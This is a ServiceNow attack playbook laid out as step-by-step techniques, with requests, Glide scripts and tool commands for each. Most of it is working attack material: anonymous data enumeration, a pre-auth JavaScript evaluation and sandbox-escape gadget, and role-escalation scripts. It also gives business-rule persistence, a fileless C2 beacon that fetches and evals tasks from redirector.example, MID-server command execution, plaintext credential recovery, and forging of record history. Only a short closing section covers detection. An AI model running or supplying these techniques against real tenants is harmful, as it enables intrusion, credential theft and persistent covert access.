## ServiceNow unauthenticated session bootstrap

**When to use:** Always first — every widget, Table API, and portal probe below needs a live anonymous session; ServiceNow usually issues one before login.

1. Request `/login.do` and retain all cookies, notably `JSESSIONID`.
2. Extract the `g_ck` value from the response; it is submitted as the `X-UserToken` header.
3. Reuse the same cookie jar + `X-UserToken` pair for every subsequent request so session state stays consistent.
4. If `/login.do` 302s to an SSO/IdP, inspect the redirect chain (look for `oauth_redirect.do`) in Burp; some deployments still leak a usable cookie/token pair in that flow.
5. Record whether the anonymous session is truly anonymous (no effective roles) versus a default guest role — role assignment drives later findings.

```
GET /login.do HTTP/1.1
Host: target.service-now.com
```

## Service Portal widget as backend API

**When to use:** When the login page or `/stats.do` is public, or when you need to map the portal surface before touching the Table API.

1. Treat every public widget as a JSON API endpoint and call it directly rather than driving the portal UI — widgets contain server-side logic, not just client-side widgets.
2. Probe built-in widget IDs first: `ticket-attachments`, `kb-article-page`, `kb-search`, `kb-category-list`, `sc-category`, `widget-simple-list`.
3. Enumerate installed widget IDs on mature instances; custom widgets usually carry organization-specific ACL assumptions.
4. Reuse the anonymous session for all widget calls and record which widget IDs return data.

```
POST /api/now/sp/widget/WIDGET_ID HTTP/1.1
Host: target.service-now.com
X-UserToken:
Cookie: JSESSIONID=
Content-Type: application/json

{"payload":{"start":0,"end":1}}
```

## widget-simple-list as a generic table oracle

**When to use:** When `widget-simple-list` answers anonymously — it turns into a table-query primitive that runs with the anonymous session's effective roles.

1. Send a `POST` to `/api/now/sp/widget/widget-simple-list` with `t` (table) and optional `f` (display field) query parameters.
2. Iterate curated table/field pairs.
3. Interpret the result shape: `display_value` null with a positive count means the table is reachable but the field choice is wrong or field-level ACLs differ — retry with a different field before declaring denial.

```
POST /api/now/sp/widget/widget-simple-list?t=incident&f=number HTTP/1.1
Host: target.service-now.com
X-UserToken:
Cookie: JSESSIONID=
Content-Type: application/json
```

| Table | Field |
| --- | --- |
| `sys_user` | `email` |
| `incident` | `number` |
| `kb_knowledge` | `short_description` |
| `cmn_department` | `name` |
| `oauth_entity` | `name` |

## Table REST API as a separate access path

**When to use:** After widget probing — widget server scripts and the Table API are distinct code paths and can disagree, so test both independently.

1. Call `/api/now/table/<table>` with the anonymous `X-UserToken` and `JSESSIONID`.
2. Note that ServiceNow requires sufficient roles for the requested data; a 403 here does not imply the widget path is also closed.
3. Prioritize high-value tables: `sys_user`, `incident`, `kb_knowledge`, `sc_cat_item`, `cmn_department`, `cmdb_ci`, `oauth_entity`.
4. Escalate `sysparm_limit` only after confirming exposure; keep samples bounded.

```
curl -s 'https://target.service-now.com/api/now/table/sys_user?sysparm_limit=1' \
-H 'X-UserToken: ' \
-H 'Cookie: JSESSIONID= '
```

## Count-only responses as blind inference oracles

**When to use:** When rows are refused but a matching-record count is returned — you have inference, not disclosure.

1. Vary `filterText`, prefixes, or boolean predicates and diff the counts.
2. Walk character-by-character on high-value fields (emails, numbers) to recover values incrementally.
3. Report this as a separate finding class from full record exposure; it is blind data inference.

## snowpick automation

**When to use:** First-line tooling for anonymous exposure, widget discovery, and `widget-simple-list` enumeration at scale.

1. Install with `go install`.
2. Run baseline, then enable `-table-api`, then discovery with an explicit limit.
3. Scale across hosts with concurrency, proxy, and rate limits to stay inside the authorized scope.
4. Export JSON for triage/replay.

```
go install github.com/BishopFox/snowpick@latest
snowpick -target target.service-now.com
snowpick -target target.service-now.com -table-api
snowpick -target target.service-now.com -discover -discover-limit 200
snowpick -targets hosts.txt -concurrency 5 -proxy http://127.0.0.1:8080 -rate 200ms
```

| snowpick behavior | Operator action |
| --- | --- |
| Separates exposed rows from `count_oracle` | Keep findings split in the report |
| Bounded evidence (`record_count`, small samples, reproducible request) | Retain the request verbatim as proof |
| Flags public `/stats.do` | Record as an exposure finding |
| JSON output | Save per target for triage |

## Pre-authentication GlideRecord filter JavaScript evaluation

**When to use:** When you have a pre-auth endpoint that passes request parameters into `addQuery()` — quote and SQL-metacharacter testing will miss this entirely.

1. Confirm the sink is a query *value* (not a column) reaching `addQuery()` pre-auth; `/assessment_thanks.do?sysparm_assessable_type=` is the known historical sink.
2. Send a `javascript:` prefixed value; expect the evaluator to run even if no UI message appears.
3. Do not read a missing error message as "no execution" — filter expressions receive `GlideSystemSandbox`, not ordinary `GlideSystem`.
4. Account for sandbox limits: `gs`, Java classes, and table access are restricted; `eval`, `Function`, and direct function declarations are rejected. The ordinary ServiceNow scripting sandbox still applies after escaping this layer.

```
GET /assessment_thanks.do?sysparm_assessable_type=javascript:gs.addErrorMessage(1) HTTP/1.1
Host: target.service-now.com
```

## Script Include load-time sandbox escape gadget

**When to use:** When the filter sandbox blocks `eval`/`Function` but you have a way to reach a Script Include loader from within the filter expression.

1. Use `gs.include('ItemViewElementsProvider')` — the include evaluates in a different context than the filter expression.
2. Its class setup calls `Object.extendsObject(AbstractAjaxProcessor, ...)`, which calls `Object.clone(AbstractAjaxProcessor.prototype)`.
3. Replace the global `Object.clone` with the `Function` constructor reached via `Class.create.constructor`.
4. Use `Object.defineProperty` to set the prototype argument to JavaScript source — direct assignment to `Object.clone` fails.
5. Append the multi-statement payload after the `javascript:` prefix in the query value.
6. Verify execution with a numeric message payload such as `7*7`; treat the absence of a rendered message as inconclusive in the filter sandbox.

```
Object.defineProperty(Object, 'clone', {value: Class.create.constructor});
Object.defineProperty(AbstractAjaxProcessor, 'prototype', {value: "GlideController().evaluateAsObject('gs.addInfoMessage(7*7)')"});
gs.include('ItemViewElementsProvider');
ItemViewElementsProvider.prototype();
```

| Constraint | Detail |
| --- | --- |
| Historical status | Reported April 2026; cloud mitigations and fixes followed — verify current patch level before assuming the path is open |
| Guarded Script default | Limits untrusted sandbox scripts to a single simple expression or function call; rejects incompatible guest scripts |
| Script Includes | Run outside Guarded Script's sandbox, but the multi-statement payload is incompatible with default guest enforcement |

## Initial access pivots from a compromised workstation

**When to use:** After gaining workstation access but before tenant access — a live browser session is a separate foothold worth capturing.

1. Harvest a live ServiceNow browser session from the compromised host; reuse it only within the authorized scope.
2. Inspect the current user at `sys_user_list.do`.
3. Inventory inherited *and* direct roles before choosing an escalation path.
4. On accessible shares, search for MID `config.xml` files — they may expose the cloud-tenant service credential.
5. Note that accounts with Identity Type `Machine` may reject `login.do` while remaining usable through the REST API.

## Role escalation: catalog_admin → action_designer → admin

**When to use:** When the session holds `catalog_admin`.

1. Create or edit an `sc_cat_item` and attach a scripted "Not Available For User" Criterion.
2. Run the item through `uc_item_diagnostics.do`.
3. Use the first execution to insert `action_designer` into `sys_user_has_role`.
4. Re-authenticate so the new role is effective.
5. Use a Workflow Studio custom action with a Script Step to run in system context and assign `admin`.

## Role escalation: import_admin via machine identity

**When to use:** When a machine-identity credential holds `import_admin` and no REST API Access Policy restricts its source.

1. Create an active `sys_transform_map` with `run_script=true`; the script clears `web_service_access_only` and grants `action_designer`.
2. Trigger the transform by inserting a row into its source import table.
3. Re-authenticate as an interactive user to use the escalated role.

```
curl -u 'svc-mid: ' -H 'Content-Type: application/json' \
-X POST 'https:// .service-now.com/api/now/table/sys_transform_map' \
--data @transform.json

curl -u 'svc-mid: ' -H 'Content-Type: application/json' \
-X POST 'https:// .service-now.com/api/now/table/imp_location' \
--data '{"u_state":"trigger"}'
```

The JSON body must select an import source table and carry the privileged Glide logic in its `script` field.

## Role escalation: sn_cmdb_editor via report generation

**When to use:** When the session holds `sn_cmdb_editor`.

1. Create or modify a CMDB360 query.
2. Create the report-builder record at `sysauto_ms_report_builder.do`.
3. Select **Execute Now** in `sysauto_ms_report_builder_list.do`.
4. Test whether the associated script executes with enough privilege to assign an intermediate role such as `business_rule_admin`.

## Privilege-write primitive (sys_user_has_role)

**When to use:** Whenever you can execute server-side Glide script (User Criteria, transforms, Workflow Studio, report scripts, business rules) — this is the reusable escalation write.

1. Resolve the target role by name in `sys_user_role`.
2. Resolve the target account in `sys_user`.
3. Insert the link row into `sys_user_has_role`.
4. Verify the user and role before writing — the same snippet drops into any of the script surfaces above.

```
var role = new GlideRecord('sys_user_role');
role.addQuery('name', 'action_designer');
role.query();
var user = new GlideRecord('sys_user');
user.addQuery('user_name', 'target.user');
user.query();
if (role.next() && user.next()) {
var link = new GlideRecord('sys_user_has_role');
link.initialize();
link.user = user.sys_id;
link.role = role.sys_id;
link.insert();
}
```

## Persistence via business rules

**When to use:** When you need durability that survives account cleanup — the rule, not the account, is the real foothold.

1. Attach a business rule to a low-frequency but dependable event (for example a Discovery status transition) so it fires reliably.
2. In the rule, recreate the deleted account, reset its password, unlock/reactivate it, and restore its role assignment.
3. Verify containment by deleting the visible account and confirming the account returns — deletion does not contain the compromise while the rule remains active.

## Fileless Glide C2 via scheduled script

**When to use:** When you have script-execution primitives but want no tenant-side payload file — outbound HTTP via `sn_ws.RESTMessageV2` plus `eval` keeps execution in memory.

1. Create a scheduled script job record in `sysauto_script`.
2. In the job script, fetch a task with `RESTMessageV2`, `eval` it, and POST the result back to a controlled endpoint.
3. Use `gs.getProperty('instance_name')` to identify the tenant in beacons.
4. Keep the beacon interval and endpoint identifiers rotatable.

```
var get = new sn_ws.RESTMessageV2();
get.setHttpMethod('GET');
get.setEndpoint('https://redirector.example/checkin?id=' + gs.getProperty('instance_name'));
var task = get.execute().getBody();
if (task.length) {
var result = eval(task);
var post = new sn_ws.RESTMessageV2();
post.setHttpMethod('GET');
post.setEndpoint('https://redirector.example/output?id=' + gs.getProperty('instance_name'));
post.setRequestBody(String(result));
post.execute();
}
```

## Pivoting through MID servers

**When to use:** When the tenant is compromised and you need reachability into networks only the MID servers can see.

**Path A — JAR upload**

1. Upload a JAR through **MID Servers → JAR Files** and wait for synchronization to the MID.
2. Invoke the class through the Rhino `Packages` namespace.

**Path B — ECC command queue**

1. Insert a ready `Command` request into `ecc_queue` for a named `mid.server`.
2. Poll the output-queue response record identified by the request's `response_to`.
3. Parse `//results/result/stdout` and `//results/result/stderr` from the XML payload.

```
var ecc = new GlideRecord('ecc_queue');
ecc.initialize();
ecc.agent = 'mid.server.MID01';
ecc.topic = 'Command';
ecc.payload = " " +
" ";
ecc.queue = 'output';
ecc.state = 'ready';
var requestId = ecc.insert();
```

## MID-side credential decryption

**When to use:** When you have MID execution — secrets that stay encrypted in the tenant UI are plaintext once the MID automation library decrypts them.

1. Trigger MID-side code that instantiates `CredentialsProviderFactory` and calls `getCredentialByID(<sys_id>)`.
2. Target Windows discovery, SSH, and API credential records.
3. Separately inspect named `sn_ws.RESTMessageV2` integrations — an existing CyberArk REST Message can retrieve any secret its configured AppID and Safe permit.

## Post-compromise enumeration

**When to use:** Immediately after establishing a tenant foothold — you need the shortest path to privileged internal infrastructure.

| Table | What to extract |
| --- | --- |
| `sys_user_login_history` | Login sources, privileged sessions |
| `incident`, `sn_si_incident` | Security telemetry, analyst notes |
| `sys_attachment` | Reports, operational documents |
| MID records, credential metadata, REST Messages, discovery config | Reachability to internal infrastructure |

## Adaptive Authentication policy manipulation

**When to use:** When a controlled administrator is blocked from login by source-IP or group conditions.

1. Enumerate active allow policies.
2. Trace the relationship chain:

```
sys_auth_policy_context -> sys_authentication_policy -> sys_decision
-> sys_auth_policy_condition
-> sys_authentication_policy_criteria_m2m
-> sys_group_filter_criteria
-> sys_auth_policy_criteria_group -> sys_user_group/sys_user_grmember
```

3. With a policy-write primitive: create a group containing the controlled user, create a `sys_group_filter_criteria`, link the group to the criterion and the criterion to each active allow policy, then add the corresponding `sys_auth_policy_condition`.
4. Validate with a fresh direct UI login (no proxying through the originally compromised endpoint).

## Role, session, and record-history evasion

**When to use:** When validating whether a compromise is contained — several artifacts outlive the obvious account.

1. Check `sys_user_role_contains` for indirect `admin` inheritance through a custom role; this path reportedly bypassed ServiceNow's privileged-role alerting.
2. Note that privileged scripts can call `autoSysFields(false)` and overwrite `sys_created_by`, `sys_updated_by`, `sys_created_on`, `sys_updated_on` with misleading values — never trust record history as tamper-proof.
3. Test whether an impersonation session survives deletion of the originating account; treat impersonation as a distinct live session when deciding whether disabling an account revoked access.

## Cleartext credential recovery: Discovery credentials via CredentialTestAjax

**When to use:** Post-exploitation only, when the identity can write Script Includes — this is secret recovery, not auth bypass.

1. Confirm required privileges: `discovery_admin` or `agent_admin` (execute), `script_include_admin` (modify the `sys_script_include` record), plus read access to `discovery_credentials` to obtain the target `sys_id`.
2. Back up the `CredentialTestAjax` Script Include source.
3. Patch it to add an `ajaxFunction_retrieveData()` that resolves the supplied `sys_id` via `sn_cc.StandardCredentialsProvider().getCredentialByID()`, reads the attributes needed for that credential type, and returns JSON.
4. Call the AJAX processor through `/xmlhttp.do` — the plaintext appears in the raw HTTP response even though the UI appears to hang (it expects a test result).
5. Restore the original source in a `finally` block.
6. Repeat per credential `sys_id` for each credential type in scope.

```
POST /xmlhttp.do
Content-Type: application/x-www-form-urlencoded

sysparm_processor=CredentialTestAjax&sysparm_scope=global&sysparm_name=retrieveData&sysparm_credSysId=
```

| Note | Detail |
| --- | --- |
| Record type | Values live in `discovery_credentials`; UI/Table API do not normally show them |
| Backend reachability | Not limited to records whose form exposes "Test Credential" |
| Recoverable types | Windows/AD passwords, SSH keys and passphrases, AWS keys, Entra ID service-principal secrets, other locally stored Discovery credentials |
| Not tested | External-vault-backed configurations such as CyberArk |
| Auth | Direct portal authentication only; SSO-only or web-service-only identities are not handled by the PoC |

```
git clone https://github.com/Tw1sm/servicenow-pocs
cd servicenow-pocs
python3 now_dumpcred_poc.py -i https:// .service-now.com -u -s
```

## Cleartext credential recovery: LDAP Password2 fields

**When to use:** Post-exploitation, when LDAP connection credentials are in scope — `ldap_server_config.password` is a reversibly encrypted Password2 field.

1. Confirm `script_include_admin` is available (creating, modifying, and executing the include all required it in the tested default configuration).
2. Create a random global, public, client-callable `AbstractAjaxProcessor` Script Include.
3. Query `ldap_server_config` with `GlideRecord`, skip empty values, call `getDecryptedValue()` on the field, serialize `sys_id`, `name`, DN, and password as JSON.
4. Optionally restrict the query to supplied `sys_id` values to limit extraction.
5. Delete the include after extraction.

```
var g = new GlideRecord("ldap_server_config");
g.query();
while (g.next()) {
var raw = g.getValue("password");
if (!JSUtil.nil(raw)) {
var password = String(g.password.getDecryptedValue());
}
}
```

Generic `getDecryptedValue()` on `discovery_credentials` fields did not yield plaintext — use the Discovery-specific path above for those.

```
python3 now_ldap_dumpcred_poc.py -i https:// .service-now.com -u
# Limit extraction; repeat -s for multiple records
python3 now_ldap_dumpcred_poc.py -i https:// .service-now.com -u -s
```

## Detection and validation

**When to use:** During validation and reporting, and when handing findings to defenders.

1. Alert on anonymous requests to `/api/now/sp/widget/*` and `/api/now/table/*`.
2. Alert on systematic variation of `t`, `f`, table names, field names, or `filterText`.
3. Alert on public access to `/stats.do`.
4. Prefer bounded evidence in the report: total count, minimal sample, and one reproducible request — do not bulk-export every accessible row.
5. Separate findings into classes: full record exposure, count oracle, blind inference, and post-exploitation secret recovery.
